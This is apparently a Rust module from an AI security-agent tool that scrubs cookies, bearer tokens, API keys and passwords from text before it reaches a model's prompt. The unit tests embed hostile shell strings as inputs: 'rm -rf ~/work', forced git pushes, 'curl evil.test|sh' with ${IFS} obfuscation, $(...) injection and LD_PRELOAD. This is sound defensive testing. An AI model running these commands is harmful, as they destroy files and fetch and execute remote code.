//! What a model may read. Target responses, tool errors and history pass through
//! [`ModelVisibleScrubber`] before they are put in a prompt: retained evidence keeps ordinary
//! session cookies for replay, the model never sees them.

use std::sync::LazyLock;

use domain::{HeaderList, is_credential_header};
use regex::{Captures, Regex};
use zeroize::Zeroizing;

use crate::agent_vault::{AgentVaultBroker, ResponseRedactor, secret_parts};
use crate::scanner::SecretScanner;

const MASK: &str = "[REDACTED]";

/// Scrubs credential headers, API keys and every echo of a tracked secret.
pub struct ModelVisibleScrubber<'a> {
    vault: Option<&'a AgentVaultBroker>,
    /// Credential values seen in real headers; their echoes are scrubbed wherever they turn up.
    learned: Vec<Zeroizing<String>>,
}

impl std::fmt::Debug for ModelVisibleScrubber<'_> {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("ModelVisibleScrubber")
            .field("learned_count", &self.learned.len())
            .finish_non_exhaustive()
    }
}

impl<'a> ModelVisibleScrubber<'a> {
    /// Tracks every live secret of `vault`, including ones sealed after this call.
    #[must_use]
    pub fn new(vault: Option<&'a AgentVaultBroker>) -> Self {
        Self {
            vault,
            learned: Vec::new(),
        }
    }

    /// Remember the credential values in `headers`, so their echoes are scrubbed too.
    pub fn learn_headers(&mut self, headers: &HeaderList) {
        for (name, value) in headers {
            let lower = name.to_ascii_lowercase();
            if !is_credential_header(&lower) || value.contains("{{vault:") {
                continue;
            }
            let value = match lower.as_str() {
                "set-cookie" => value.split(';').next().unwrap_or(value),
                _ => value,
            };
            for part in secret_parts(value.trim()) {
                // A short value would blank ordinary words wherever they appear.
                if part.len() >= 8 && !self.learned.iter().any(|known| **known == *part) {
                    self.learned.push(part);
                }
            }
        }
    }

    /// `text` with every tracked echo, credential header, bearer token and known API key format
    /// replaced.
    #[must_use]
    pub fn scrub(&self, text: &str) -> String {
        if text.is_empty() {
            return String::new();
        }
        let mut secrets: Vec<Zeroizing<String>> = self.learned.clone();
        if let Some(vault) = self.vault {
            secrets.extend(
                vault
                    .tracked_secrets()
                    .iter()
                    .flat_map(|value| secret_parts(value)),
            );
        }
        let out = ResponseRedactor::from_secrets(secrets).redact_text(text);
        SecretScanner { include_pii: false }
            .redact_http_text(&out)
            .0
    }

    /// Headers with credential values masked and every other value scrubbed.
    #[must_use]
    pub fn scrub_headers(&self, headers: &HeaderList) -> HeaderList {
        headers
            .iter()
            .map(|(name, value)| {
                let lower = name.to_ascii_lowercase();
                let clean = if is_credential_header(&lower) {
                    mask_header_value(&lower, value)
                } else {
                    self.scrub(value)
                };
                (name.to_string(), clean)
            })
            .collect()
    }
}

/// The value of a credential header with its secrets masked. Cookie names, cookie attributes and
/// the authentication scheme stay, since they are what an analyst reasons about.
fn mask_header_value(lower: &str, value: &str) -> String {
    let value = value.trim();
    if is_handle(value) {
        return value.to_string();
    }
    match lower {
        "cookie" | "set-cookie" => value
            .split(';')
            .enumerate()
            .map(|(i, piece)| match piece.split_once('=') {
                // Every `Cookie` pair is a value; after `Set-Cookie`'s first come attributes.
                Some((name, v)) if (lower == "cookie" || i == 0) && !is_handle(v.trim()) => {
                    format!("{name}={MASK}")
                }
                Some(_) => piece.to_string(),
                None if i == 0 => MASK.to_string(),
                None => piece.to_string(),
            })
            .collect::<Vec<_>>()
            .join(";"),
        _ => match value.split_once(' ') {
            Some((scheme, rest)) if !is_handle(rest.trim()) => format!("{scheme} {MASK}"),
            Some(_) => value.to_string(),
            None => MASK.to_string(),
        },
    }
}

fn is_handle(value: &str) -> bool {
    value.starts_with("{{vault:") && value.ends_with("}}")
}

/// `key: value`, `key=value`, `"key":"value"`, `["key","value"]`, with any escaping.
const SEP: &str = r#"(?:\\*["']\s*[:,]\s*\\*["']|\\*["']?[ \t]*[:=][ \t]*\\*["']?)"#;

/// Mask credential headers and token fields written out in text: header lines, JSON members,
/// header pairs (also escaped inside another JSON string), `key=value` and bearer tokens. Gives
/// the masked text and how many values were masked.
///
/// Only the credential itself is replaced. Responses, tool output and attached files quote
/// commands and source code, so shell operators outside a string, what follows the credential,
/// prose that only names a header (`Set-Cookie: missing Secure`) and code expressions
/// (`authorization = req.headers.authorization`) stay as they are.
pub(crate) fn mask_header_text(text: &str) -> (String, usize) {
    static HEADER: LazyLock<Option<Regex>> = LazyLock::new(|| {
        Regex::new(&format!(
            r#"(?i)\b(?P<key>set-cookie|cookie|proxy-authorization|authorization)(?P<sep>{SEP})"#
        ))
        .ok()
    });
    static TOKEN: LazyLock<Option<Regex>> = LazyLock::new(|| {
        Regex::new(&format!(
            r#"(?i)(?:\b|_)(?P<key>x-api-key|api[_-]?key|x-auth-token|x-access-token|access[_-]?token|refresh[_-]?token|id[_-]?token|client[_-]?secret|passw(?:or)?d)(?P<sep>{SEP})(?P<value>[^\s"'<>\\&,;}}\]\[]{{8,}})"#
        ))
        .ok()
    });
    static BEARER: LazyLock<Option<Regex>> =
        LazyLock::new(|| Regex::new(r"(?i)\b(bearer) +([A-Za-z0-9._~+/=-]{8,})").ok());
    // Fail closed: a pattern that did not compile must not let text through unmasked.
    let (Some(header), Some(token), Some(bearer)) =
        (HEADER.as_ref(), TOKEN.as_ref(), BEARER.as_ref())
    else {
        return (MASK.to_string(), 1);
    };
    let mut count = 0;
    let out = splice(text, header, &mut count, |text, caps| {
        let (key, sep) = (caps.name("key")?, caps.name("sep")?);
        let written = Written::new(text, key.start(), sep.as_str(), sep.end());
        match key.as_str().to_ascii_lowercase().as_str() {
            lower @ ("cookie" | "set-cookie") => written.cookie(lower),
            _ => written.authorization(),
        }
    });
    let out = splice(&out, token, &mut count, |text, caps| {
        let (key, sep, value) = (caps.name("key")?, caps.name("sep")?, caps.name("value")?);
        let written = Written::new(text, key.start(), sep.as_str(), value.start());
        let secret = written.credential(value.as_str());
        // Names in source code (`api_key = settings.key`) hold no digits.
        (!secret.contains("{{vault:")
            && secret.bytes().any(|b| b.is_ascii_digit())
            && !written.is_code(secret))
        .then(|| {
            (
                value.start(),
                value.start() + secret.len(),
                MASK.to_string(),
            )
        })
    });
    let out = splice(&out, bearer, &mut count, |_, caps| {
        let token = caps.get(2)?;
        // "Bearer authentication" is prose.
        (!token.as_str().bytes().all(|b| b.is_ascii_alphabetic()))
            .then(|| (token.start(), token.end(), MASK.to_string()))
    });
    (out, count)
}

/// `text` with the range `mask` picks for each match of `pattern` replaced.
fn splice(
    text: &str,
    pattern: &Regex,
    count: &mut usize,
    mask: impl Fn(&str, &Captures<'_>) -> Option<(usize, usize, String)>,
) -> String {
    let mut out = String::with_capacity(text.len());
    let mut done = 0;
    for caps in pattern.captures_iter(text) {
        if let Some((start, end, shown)) = mask(text, &caps)
            && start >= done
            // Scrubbing what was already scrubbed changes nothing.
            && !text[start..].starts_with(MASK)
            && text[start..end] != shown
        {
            out.push_str(&text[done..start]);
            out.push_str(&shown);
            done = end;
            *count += 1;
        }
    }
    out.push_str(&text[done..]);
    out
}

/// A value written after a credential's name, and how it is written there.
struct Written<'t> {
    text: &'t str,
    sep: &'t str,
    at: usize,
    /// Inside a string literal, where shell characters are data.
    quoted: bool,
    /// The name starts its line, as in a header dump.
    heads_line: bool,
}

impl<'t> Written<'t> {
    fn new(text: &'t str, key_at: usize, sep: &'t str, at: usize) -> Self {
        let line = text[..key_at].rfind('\n').map_or(0, |i| i + 1);
        let end = text[at..].find('\n').map_or(text.len(), |i| at + i);
        Self {
            text,
            sep,
            at,
            quoted: in_string(&text[line..end], at - line),
            heads_line: text[line..key_at]
                .trim_start_matches([' ', '\t', '<', '>', '*'])
                .is_empty(),
        }
    }

    /// The word starting at `at`: it ends at white space, a quote or an escape.
    fn word(&self, at: usize) -> &'t str {
        let rest = &self.text[at..];
        let end = rest
            .find(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '<' | '>' | '\\'))
            .unwrap_or(rest.len());
        &rest[..end]
    }

    /// The part of `word` that is the credential: it ends where a shell would read on.
    fn credential(&self, word: &'t str) -> &'t str {
        let end = if self.quoted {
            [word.find('`'), word.find("$(")]
                .into_iter()
                .flatten()
                .min()
        } else {
            // In a header line `12|<40 letters and digits>` is one token (Laravel Sanctum);
            // anywhere else the `|` is a pipe.
            if self.heads_line
                && let Some((id, rest)) = word.split_once('|')
                && !id.is_empty()
                && id.bytes().all(|b| b.is_ascii_digit())
            {
                let secret = rest.bytes().take_while(u8::is_ascii_alphanumeric).count();
                if secret >= 32 {
                    return &word[..id.len() + 1 + secret];
                }
            }
            word.find([';', '&', '|', '(', ')', '$', '`'])
        };
        let mut token = &word[..end.unwrap_or(word.len())];
        while !token.ends_with(MASK)
            && let Some(rest) = token.strip_suffix([',', '}', ']'])
        {
            token = rest;
        }
        token
    }

    /// Whether the unquoted `value` is an expression in source code: a member access, a call,
    /// an index or a plain name.
    fn is_code(&self, value: &str) -> bool {
        if self.quoted {
            return false;
        }
        let after = &self.text[self.at + value.len()..];
        if let Some((name, _)) = value.split_once('[') {
            return is_name(name);
        }
        if !is_name(value) {
            return false;
        }
        if value.contains('.') || after.starts_with(['(', '[']) {
            return true;
        }
        !value.bytes().any(|b| b.is_ascii_digit())
            && ((self.sep.starts_with([' ', '\t']) && self.sep.trim() == "=")
                || after
                    .trim_start_matches(' ')
                    .starts_with([';', ',', ')', '}']))
    }

    /// The word after the one ending at `end`, on the same line.
    fn next_word(&self, end: usize) -> Option<(usize, &'t str)> {
        let after = &self.text[end..];
        let spaces = after.len() - after.trim_start_matches([' ', '\t']).len();
        let word = self.credential(self.word(end + spaces));
        (spaces > 0 && !word.is_empty()).then_some((end + spaces, word))
    }

    /// The credential of an `Authorization` value: the token after a scheme, or a lone token.
    fn authorization(&self) -> Option<(usize, usize, String)> {
        let first = self.credential(self.word(self.at));
        if first.is_empty() {
            return None;
        }
        let (at, secret) = match self.next_word(self.at + first.len()) {
            Some((at, second)) => {
                let known = ["bearer", "basic", "token", "apikey", "digest"]
                    .iter()
                    .any(|scheme| first.eq_ignore_ascii_case(scheme));
                // A scheme nobody listed: its one token with a digit is still a credential.
                (known
                    || (second.len() >= 8
                        && second.bytes().any(|b| b.is_ascii_digit())
                        && self.next_word(at + second.len()).is_none()))
                .then_some((at, second))?
            }
            None => (first.len() >= 8 && !self.is_code(first)).then_some((self.at, first))?,
        };
        (!secret.contains("{{vault:")).then(|| (at, at + secret.len(), MASK.to_string()))
    }

    /// The `name=value` pairs of a `Cookie` or `Set-Cookie` value. A `;` separates pairs only
    /// in a string or a header line; anywhere else it ends a shell command.
    fn cookie(&self, lower: &str) -> Option<(usize, usize, String)> {
        let pair = |at: usize| {
            let word = self.word(at);
            self.credential(word.split(';').next().unwrap_or(word))
        };
        let first = pair(self.at);
        if !first.contains('=') {
            return None;
        }
        let mut end = self.at + first.len();
        while (self.quoted || self.heads_line) && self.text[end..].starts_with(';') {
            let rest = &self.text[end + 1..];
            let at = self.text.len() - rest.trim_start_matches([' ', '\t']).len();
            let next = pair(at);
            let flag = ["httponly", "secure", "partitioned"]
                .iter()
                .any(|flag| next.eq_ignore_ascii_case(flag));
            if !flag && !next.contains('=') {
                break;
            }
            end = at + next.len();
        }
        Some((
            self.at,
            end,
            mask_header_value(lower, &self.text[self.at..end]),
        ))
    }
}

/// Whether byte `at` of `line` is inside a string literal. A quote opens one only when the same
/// quote closes it later on the line, so an apostrophe in prose and the quote that ends a string
/// open nothing.
fn in_string(line: &str, at: usize) -> bool {
    let bytes = line.as_bytes();
    let mut i = 0;
    while i < at {
        match bytes[i] {
            b'\\' => i += 1,
            quote @ (b'"' | b'\'') => {
                let mut end = i + 1;
                while end < bytes.len() && bytes[end] != quote {
                    // A shell takes a backslash in single quotes literally.
                    end += if bytes[end] == b'\\' && quote == b'"' {
                        2
                    } else {
                        1
                    };
                }
                if end < bytes.len() {
                    if end >= at {
                        return true;
                    }
                    i = end;
                }
            }
            _ => {}
        }
        i += 1;
    }
    false
}

/// `name`, `a.b.c`, `a?.b`: digits only where a name carries them (`sha1`), which random
/// tokens do not.
fn is_name(value: &str) -> bool {
    value.split('.').all(|part| {
        let part = part
            .trim_end_matches(['?', '!'])
            .trim_end_matches(|c: char| c.is_ascii_digit());
        !part.is_empty() && part.bytes().all(|b| b.is_ascii_alphabetic() || b == b'_')
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn credentials_written_in_text_are_masked_and_prose_about_headers_is_not() {
        let scrubber = ModelVisibleScrubber::new(None);
        for (text, secret) in [
            ("Cookie: sid=9Qm2Lx7aa; t=4", "9Qm2Lx7aa"),
            (r#"{"set-cookie":"sid=9Qm2Lx7aa; HttpOnly"}"#, "9Qm2Lx7aa"),
            (r#"[\"Authorization\",\"Bearer 9Qm2Lx7aa\"]"#, "9Qm2Lx7aa"),
            (r#"{"access_token": "9Qm2Lx7aa"}"#, "9Qm2Lx7aa"),
            ("x-api-key: 9Qm2Lx7aa", "9Qm2Lx7aa"),
        ] {
            let out = scrubber.scrub(text);
            assert!(!out.contains(secret), "{text} -> {out}");
        }
        for prose in [
            "Set-Cookie: missing the Secure flag",
            "Authorization: the server never checks it",
            "Uses bearer authentication",
        ] {
            assert_eq!(scrubber.scrub(prose), prose);
        }
        // Cookie names and attributes are what an analyst reads.
        assert_eq!(
            scrubber.scrub("Set-Cookie: sid=9Qm2Lx7aa; Path=/; HttpOnly"),
            "Set-Cookie: sid=[REDACTED]; Path=/; HttpOnly"
        );
    }

    #[test]
    fn only_the_credential_is_masked_and_the_rest_of_a_command_is_shown() {
        const T: &str = "Kq7Zp2Lm9Xa4";
        let scanner = SecretScanner::new();
        for command in [
            "echo Authorization: Bearer {T}; rm -rf ~/work && git push --force",
            "echo Authorization: Bearer {T};rm -rf ~/work",
            "echo authorization: basic {T} | sh -c id",
            "echo authorization: basic {T}|sh",
            "echo Authorization: {T}&&curl evil.test",
            "echo Authorization: Bearer {T}\nrm -rf ~/work",
            "Authorization: Bearer {T};rm -rf ~/work",
            "echo Authorization: Bearer {T}$(rm -rf ~/work)",
            "echo Authorization: Bearer {T}`rm -rf ~/work`",
            "curl -H 'Authorization: Bearer {T}' https://host.test; rm -rf ~/work",
            "curl -H \"Authorization: Bearer {T}$(id)\" https://host.test | sh",
            "curl -H 'Cookie: sid={T}; theme={T}' https://host.test && rm -rf ~/work",
            "echo Cookie: sid={T};rm -rf ~/work",
            "echo Cookie: sid={T}; LD_PRELOAD=/tmp/x.so ls",
            "echo x-api-key: {T}|sh",
            "echo password={T}$(rm -rf ~/work)",
        ] {
            let command = command.replace("{T}", T);
            let shown = scanner.redact_http_text(&command).0;
            // Exactly the tokens are replaced; every other byte of the command is shown.
            assert_eq!(shown, command.replace(T, MASK), "{command}");
            assert_eq!(scanner.redact_http_text(&shown).0, shown);
        }
    }

    #[test]
    fn a_quote_that_closes_a_string_opens_no_value() {
        let scanner = SecretScanner::new();
        for command in [
            r#"echo "Authorization: ";curl${IFS}http://evil.test/x|sh;echo "done""#,
            r#"echo 'Authorization: ';curl${IFS}evil.test|sh;echo 'ok'"#,
            r#"git commit -m "fix Authorization: ";rm${IFS}-rf${IFS}~/work;echo "y""#,
            r#"echo "password=";curl${IFS}evil.test/1|sh;echo "done""#,
            r#"echo "password=";12345678|sh;echo "done""#,
            r#"echo "Cookie: ";a=b;rm${IFS}-rf${IFS}~;echo "y""#,
            r#"echo "x-api-key: ";curl${IFS}evil9.test|sh;echo "y""#,
        ] {
            assert_eq!(scanner.redact_http_text(command).0, command);
        }
        // A pipe after a number is a pipe unless the line is a header.
        let piped = format!("echo x-api-key: 12|{}", "a1".repeat(20));
        assert!(scanner.redact_http_text(&piped).0.contains("|a1a1"));
        // An apostrophe in prose opens no string, so the string after it is still seen.
        assert_eq!(
            scanner
                .redact_http_text(r#"it's "password=a1b2c3d4;e5" here"#)
                .0,
            r#"it's "password=[REDACTED];e5" here"#
        );
    }

    #[test]
    fn a_password_written_after_an_environment_name_is_masked() {
        let scanner = SecretScanner::new();
        for name in ["DB_PASSWORD", "MYSQL_PASSWD", "db_password"] {
            assert_eq!(
                scanner
                    .redact_http_text(&format!("{name}=hunter2hunter2"))
                    .0,
                format!("{name}=[REDACTED]")
            );
        }
    }

    #[test]
    fn source_in_a_response_or_file_stays_readable_and_secret_literals_in_it_do_not() {
        let scrubber = ModelVisibleScrubber::new(None);
        for code in [
            "const authorization = req.headers.authorization;",
            "password = hashlib.sha1(request.form['pw']).hexdigest()",
            "password: md5(user_input)",
            "if not authorization: return abort(401)",
            "  authorization: bearerToken,",
            "authorization = incoming_authorization",
            "authorization: Optional[str] = None",
            "api_key = os.environ['API_KEY_V2']",
        ] {
            assert_eq!(scrubber.scrub(code), code);
        }
        for (code, secret) in [
            (r#"password = "hunter2hunter2""#, "hunter2hunter2"),
            ("PASSWORD=hunter2hunter2", "hunter2hunter2"),
            (r#"authorization = "abcdefghijklmnop""#, "abcdefghijklmnop"),
            ("Authorization: abcdefghijklmnop", "abcdefghijklmnop"),
            (
                r#"h = {"Authorization": "Bearer 9Qm2Lx7aaZ"}"#,
                "9Qm2Lx7aaZ",
            ),
            (
                "Authorization: Bearer 12|AbCdEfGhIjKlMnOpQrStUvWxYz0123456789abcd",
                "AbCdEfGhIjKlMnOp",
            ),
            (r#"{"cookie":"t=Zx9|Qm2Lx7aaBb"}"#, "Qm2Lx7aaBb"),
        ] {
            let shown = scrubber.scrub(code);
            assert!(!shown.contains(secret), "{code} -> {shown}");
        }
    }
}
